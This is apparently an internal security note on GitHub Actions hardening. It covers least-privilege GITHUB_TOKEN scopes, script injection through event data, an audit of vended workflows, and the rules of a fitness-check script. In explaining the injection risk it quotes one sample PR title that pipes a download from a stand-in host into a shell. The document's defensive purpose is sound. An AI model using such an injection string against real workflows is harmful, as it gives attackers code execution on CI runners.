# Security front: GITHUB_TOKEN least privilege and workflow injection

## Why (research, own words)

Every job receives a `GITHUB_TOKEN`. If the workflow does not say how much
power it has, it gets the repository or organisation default, which on older
repos is read+write on contents, packages, pull requests and more. Any step
that goes wrong (a hijacked action, a poisoned dependency, a script bug) then
holds a token that can push code or publish a package. GitHub's hardening
guide says to give the token the minimum, start with `contents: read`, and
raise a scope only on the job that needs it. A top-level `permissions:` block
makes the baseline explicit; a per-job block overrides it for one job.

Two dangerous patterns turn event data into code:

- `${{ github.event.pull_request.title }}` (or a branch name, a commit message,
  `github.head_ref`) pasted into a `run:` step. GitHub expands the expression
  into the script text before the shell reads it, so a title like
  `"; curl evil | sh #` runs. Fix: pass it through `env:` and use `"$VAR"`.
- `pull_request_target` (runs in the base repo with a write token and secrets)
  combined with a checkout of the PR head: untrusted code runs with those
  powers. No vended workflow needs the trigger, so the check refuses it.

Sources:

- GitHub, "Security hardening for GitHub Actions" (sections "Use secrets",
  "Good practices for mitigating script injection attacks", "Controlling
  permissions for GITHUB_TOKEN"):
  https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions
- GitHub, "Controlling permissions for GITHUB_TOKEN":
  https://docs.github.com/en/actions/writing-workflows/choosing-what-your-workflow-does/controlling-permissions-for-github_token
- OpenSSF Scorecard, "Token-Permissions" (top-level should be read-only; write
  only per job; `write-all` is the worst score) and "Dangerous-Workflow"
  (`pull_request_target` with PR-head checkout; untrusted input in scripts):
  https://github.com/ossf/scorecard/blob/main/docs/checks.md#token-permissions
  https://github.com/ossf/scorecard/blob/main/docs/checks.md#dangerous-workflow

Honest limit: a least-privilege token limits damage, it does not make a
malicious step safe, and secrets passed to a step are outside this check.

## Audit of the vended workflows (2026-12-12)

Scope: `prod-new/template/.github/workflows/{ci,pr,nightly}.yaml`, the 14
`prod-new/modules/**/.github/workflows/*.yml`, and the infra-terraform example
`ci/terraform.yml`. template-crud vends no workflow.

- Every file already has a top-level `permissions: contents: read`. No
  `write-all`, no `pull_request_target`.
- Elevations: `pr.yaml` `attest-build` (`id-token`, `attestations`, needs
  attest-build-provenance); terraform plan/apply/drift (`id-token`, needs
  configure-aws-credentials); `monorepo-ci` `required` (`actions: read`, a read
  scope). All justified, all per job.
- `${{ github.event.* }}` appears 6 times, never inside a `run:`: `env:` blocks
  (ci.yaml acceptance base, monorepo-ci, php/ruby BASE_SHA) and one
  `build-args:` input of a build action (`head_commit.timestamp`, a machine
  timestamp, not attacker-chosen text). Nothing to fix; the check keeps it so.

## The check

`prod-new/template/scripts/workflow-permissions-fitness.sh` (selftest:
`scripts/tests/workflow-permissions-fitness-selftest.sh`), run by `make
workflow-permissions-fitness` inside `make check-fast` of every generated
repo. FAILs on: no top-level `permissions:`; `write-all` anywhere; any `write`
scope at the top level; a job `<scope>: write` with no step using an action
from the allowlist for that scope (`id-token` -> attest / aws configure
credentials / gcp auth / azure login; `attestations` -> attest; `packages` ->
docker login / build-push; any other write scope is never allowed);
`pull_request_target`; `${{ github.event.` or `${{ github.head_ref` inside a
`run:` value or block. Also FAILs a scan with no file or no job.

Not covered: flow-style YAML, `actions/github-script` `script:` bodies,
composite/reusable workflow internals, and whether a job's token is actually
used by the step that justifies the scope.

## This repo's own workflows (reported, not changed)

`.github/workflows/*.yaml` of production-skills: running the check against it
is clean (10 jobs, 1 workflow file): top-level read-only permissions, no
elevated scope, no `pull_request_target`, no event data in `run:`.
